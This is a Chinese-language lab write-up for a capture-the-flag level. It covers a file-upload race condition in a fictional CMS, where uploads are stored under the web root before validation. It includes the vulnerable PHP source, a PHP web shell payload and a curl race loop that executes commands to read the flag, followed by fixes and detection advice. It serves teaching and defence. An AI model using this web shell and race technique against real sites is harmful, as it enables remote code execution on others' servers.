# WriteUp · 第 06 关 Folio CMS 素材秒传

> 设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（内容管理系统） |
| 关卡 | 06 素材秒传 |
| 栈 | PHP 8.3.35 / Apache 2.4.69 |
| 镜像 | `upload-labs-next/folio-06:1` |
| 端口 | 容器 80，宿主 127.0.0.1:8086 |
| flag | `/flag`，444，root |
| 目录 | `systems/folio-cms/levels/06-instant-upload/` |

## 2. 环境与启动

```bash
cd systems/folio-cms/levels/06-instant-upload
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8086/healthz.php   # ok
bash checks/solve.sh
```

## 3. 业务链路

1. `/index.php` 是媒体库 + 秒传面板，列出已归档素材与摘要前缀。
2. 浏览器用 `crypto.subtle.digest('SHA-256')` 计算摘要，随文件一起 POST 到 `/instant.php`。
3. 服务端先查 `instant_assets` 状态里的摘要；命中则直接返回已有文件名。
4. 未命中时把文件 `move_uploaded_file()` 到 `uploads/pending/<sha256>.<ext>`，`usleep(900ms)` 后做 `getimagesize()` 校验。
5. 校验通过才 `rename()` 到 `uploads/<name>`；失败则 `unlink()` 暂存文件。

## 4. 相关源码

`src/instant.php`：

```php
$pending = $pendingDir . '/' . $hash . ($ext !== '' ? '.' . $ext : '');
if (!move_uploaded_file($file['tmp_name'], $pending)) { ... }

/* 暂存后进入内容校验：真实类型、尺寸与安全基线。 */
usleep(PENDING_TTL_US);            // 900000 微秒

$info = @getimagesize($pending);
...
if (!$isImage) {
    @unlink($pending);
    ...
}
```

`uploads/pending/` 与 `uploads/` 都在站点根目录内，Apache 对 `.php` 有默认处理器映射。

## 5. 根因

暂存目录**位于 Web 根内**，且文件在通过内容校验前已经带着攻击者指定的扩展名落盘。校验与清理发生在 900ms 之后，这期间文件可以被任意请求执行。

一句话：**安全判定发生得太晚，而文件已经先进入了可执行、可访问的位置。**

## 6. 复现步骤

### 6.1 正常上传

```bash
H=$(sha256sum hero-banner.png | awk '{print $1}')
curl -sS -F "hash=$H" -F "name=hero-banner.png" \
  -F "file=@hero-banner.png" http://127.0.0.1:8086/instant.php
# {"ok":true,"instant":false,"file":"hero-banner.png"}
```

### 6.2 竞争窗口

```bash
cat > poc.php <<'PHP'
<?php echo "RCE:" . shell_exec($_GET['c'] ?? 'id'); ?>
PHP
H=$(sha256sum poc.php | awk '{print $1}')
curl -sS -F "hash=$H" -F "name=poc.php" -F "file=@poc.php" \
  http://127.0.0.1:8086/instant.php &
for i in $(seq 1 160); do
  curl -sS "http://127.0.0.1:8086/uploads/pending/$H.php?c=cat%20/flag" && break
  sleep 0.02
done
wait
```

典型输出：

```text
RCE:flag{...}
{"ok":false,"error":"文件内容不是可识别的图片"}
```

### 6.3 反例

不带图片特征的文件最终会被清理，`uploads/pending/<hash>.php` 在请求结束后返回 404；归档目录也不会出现 `poc.php`。

## 7. flag 获取与验证

脚本执行 `cat /flag`，输出 `RCE:flag{...}`。测试断言竞争窗口内至少命中一次，并断言服务端最终仍判定不合规、恶意文件没有归档。

## 8. 修复建议

1. 暂存目录移出 Web 根（如 `/var/tmp/folio-incoming`），或由独立的下载网关提供访问。
2. 先校验再落盘；无法避免落盘时使用不可执行、不可直接访问的随机目录。
3. 归档时强制重命名并重新生成扩展名，不沿用客户端文件名。
4. 对图片做解码重绘，而不是只读头部尺寸。
5. 上传接口加并发与频率限制，缩短中间状态窗口并记录审计。

## 9. 与真实来源的差异声明

- 机制参考 upload-labs Pass-17 的「落盘 → 校验 → 删除」竞争窗口（报告 [40]），本实现把窗口固定为 900ms 以便稳定验收。
- 真实环境的窗口取决于磁盘与校验耗时，可能只有几十毫秒；本关不声称复现某个产品的具体时间参数。
- Folio 是虚构 CMS，界面按 WordPress 后台信息架构自建，未复制其代码或素材。

## 10. 检测与防御视角

审计上传目录时关注是否存在 `pending`、`tmp`、`queue` 一类可访问子目录；对上传目录关闭脚本处理器，并对「先写后删」的代码路径做竞态测试。
